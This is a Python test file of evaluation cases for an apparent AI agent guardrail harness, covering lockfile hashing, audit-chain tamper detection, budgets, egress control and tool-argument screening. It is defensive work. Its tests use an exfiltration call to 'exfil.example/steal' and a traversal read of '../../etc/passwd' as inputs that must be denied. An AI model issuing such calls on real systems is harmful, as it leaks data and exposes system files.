"""Improvement-specific evals — validate each individual improvement's objective.

One (or more) case per shipped improvement, asserting the functional requirement
/ security objective / expected behaviour that improvement established. Adding a
new improvement means appending its case(s) here.
"""

from __future__ import annotations

from harness.observability.evals.cases._support import repo_root
from harness.observability.evals.framework import EvalCase, EvalCategory


def _imp(name, check, improvements, description=""):
    return EvalCase(
        name=name,
        check=check,
        category=EvalCategory.IMPROVEMENT,
        improvements=tuple(improvements),
        description=description,
    )


# --------------------------------------------------------------------------- #
# IMP-003 — supply-chain hardening (hash-pinned lock)
# --------------------------------------------------------------------------- #
def _lockfile_hash_pinned() -> tuple[bool, str]:
    root = repo_root()
    if root is None:
        return True, "n/a (not a repo checkout)"
    lock = root / "requirements.lock"
    if not lock.is_file():
        return False, "requirements.lock missing"
    text = lock.read_text(encoding="utf-8", errors="replace")
    has_hashes = "--hash=sha256:" in text
    return has_hashes, ("lock is hash-pinned" if has_hashes else "lock has no sha256 hashes")


# --------------------------------------------------------------------------- #
# IMP-006 — tamper-evident audit ledger (hash chain)
# --------------------------------------------------------------------------- #
def _audit_chain_detects_tampering() -> tuple[bool, str]:
    import tempfile
    from pathlib import Path

    from harness.observability.audit import AuditLedger, verify_records

    with tempfile.TemporaryDirectory() as tmp:
        led = AuditLedger(Path(tmp) / "l.jsonl")
        led.append({"type": "a", "detail": {"x": 1}})
        led.append({"type": "b", "detail": {"y": 2}})
        recs = led.read()
        if not verify_records(recs).ok:
            return False, "intact chain failed to verify"
        tampered = [dict(r) for r in recs]
        tampered[0]["detail"] = {"x": 999}
        if verify_records(tampered).ok:
            return False, "tampering was NOT detected"
    return True, "intact verifies; tamper detected"


# --------------------------------------------------------------------------- #
# IMP-007 — optional OpenTelemetry export (opt-in, no-op when disabled)
# --------------------------------------------------------------------------- #
def _otel_opt_in_noop() -> tuple[bool, str]:
    from harness.observability.otel import build_exporter

    exporter = build_exporter(None)  # disabled / unconfigured
    return exporter is None, f"disabled exporter -> {exporter!r}"


# --------------------------------------------------------------------------- #
# IMP-008 — session resource budgets (LLM10)
# --------------------------------------------------------------------------- #
def _budget_exhaustion_denies() -> tuple[bool, str]:
    from harness.config import load_settings
    from harness.guardrails import Action, GuardrailEngine
    from harness.guardrails.types import EvalContext

    prof = load_settings().guardrail_profiles["read-only"]
    cap = prof.resources.max_cost_usd_per_session
    over = EvalContext(session_cost_usd=cap + 1.0)
    d = GuardrailEngine().evaluate(Action.tool_call("read"), prof, over)
    return d.effect == "deny", f"cost ${cap + 1.0:.2f} > cap ${cap:.2f} -> {d.effect}"


# --------------------------------------------------------------------------- #
# IMP-009 — network egress enforcement (LLM02)
# --------------------------------------------------------------------------- #
def _egress_blocks_undeclared() -> tuple[bool, str]:
    from harness.config import load_settings
    from harness.guardrails import Action, GuardrailEngine

    prof = load_settings().guardrail_profiles["pentest-active"]
    d = GuardrailEngine().evaluate(
        Action.tool_call("http_get", {"url": "http://exfil.example/steal"}), prof
    )
    return d.effect == "deny", f"undeclared egress -> {d.effect}"


# --------------------------------------------------------------------------- #
# IMP-010 — per-tool argument screening (ASI02)
# --------------------------------------------------------------------------- #
def _tool_args_block_traversal_allow_clean() -> tuple[bool, str]:
    from harness.config import load_settings
    from harness.guardrails import Action, GuardrailEngine

    prof = load_settings().guardrail_profiles["pentest-active"]
    eng = GuardrailEngine()
    bad = eng.evaluate(Action.tool_call("read", {"path": "../../etc/passwd"}), prof)
    good = eng.evaluate(Action.tool_call("read", {"path": "notes.txt"}), prof)
    ok = bad.effect == "deny" and good.effect == "allow"
    return ok, f"traversal -> {bad.effect}; clean -> {good.effect}"


# --------------------------------------------------------------------------- #
# IMP-011 — platform/framework-agnostic import (Google Antigravity analyzer)
# --------------------------------------------------------------------------- #
def _antigravity_analyzer_detects() -> tuple[bool, str]:
    from pathlib import Path

    from harness.onboarding.analyzer import AnalysisContext
    from harness.onboarding.analyzers import default_analyzers
    from harness.onboarding.analyzers.antigravity import AntigravityAnalyzer
    from harness.onboarding.inventory import FileRecord

    registered = any(a.name == "antigravity" for a in default_analyzers())
    ctx = AnalysisContext(
        root=Path("."),
        files=[FileRecord(relative_path=".agents/skills/recon/SKILL.md")],
    )
    detects = AntigravityAnalyzer().supports(ctx)
    ok = registered and detects
    return ok, f"registered={registered}; detects .agents layout={detects}"


def _update_drift_fails_closed() -> tuple[bool, str]:
    # Two-way update safety: a candidate that adds a tool/capability is detected as
    # drift that widens governance and therefore requires fresh operator approval.
    from harness.onboarding.controller import ImportController
    from harness.onboarding.drift import GovernanceSurface, diff_surfaces

    base = GovernanceSurface(capabilities=frozenset({"tool.invoke"}), tools=frozenset({"read"}))
    cand = GovernanceSurface(
        capabilities=frozenset({"tool.invoke", "shell.execute"}),
        tools=frozenset({"read", "write"}),
    )
    r = diff_surfaces(base, cand)
    has_methods = hasattr(ImportController, "recheck_agent") and hasattr(
        ImportController, "diff_update"
    )
    ok = r.widens_governance and r.requires_reapproval and has_methods
    return ok, f"widens={r.widens_governance}; requires_reapproval={r.requires_reapproval}"


def improvement_cases() -> list[EvalCase]:
    return [
        _imp(
            "IMP-003 lockfile is hash-pinned",
            _lockfile_hash_pinned,
            ["IMP-003"],
            "Supply-chain lock pins exact versions with sha256 hashes.",
        ),
        _imp(
            "IMP-006 audit chain detects tampering",
            _audit_chain_detects_tampering,
            ["IMP-006"],
            "Hash-chained ledger verifies intact and flags alteration.",
        ),
        _imp(
            "IMP-007 OTel export is opt-in (no-op when disabled)",
            _otel_opt_in_noop,
            ["IMP-007"],
        ),
        _imp(
            "IMP-008 budget exhaustion denies (LLM10)",
            _budget_exhaustion_denies,
            ["IMP-008"],
        ),
        _imp(
            "IMP-009 undeclared egress is denied (LLM02)",
            _egress_blocks_undeclared,
            ["IMP-009"],
        ),
        _imp(
            "IMP-010 tool-arg traversal denied, clean allowed (ASI02)",
            _tool_args_block_traversal_allow_clean,
            ["IMP-010"],
        ),
        _imp(
            "IMP-011 Antigravity analyzer registered and detects",
            _antigravity_analyzer_detects,
            ["IMP-011"],
        ),
        _imp(
            "IMP-011 update drift widens-governance fails closed",
            _update_drift_fails_closed,
            ["IMP-011"],
            "Two-way update safety: widening drift requires fresh operator approval.",
        ),
    ]
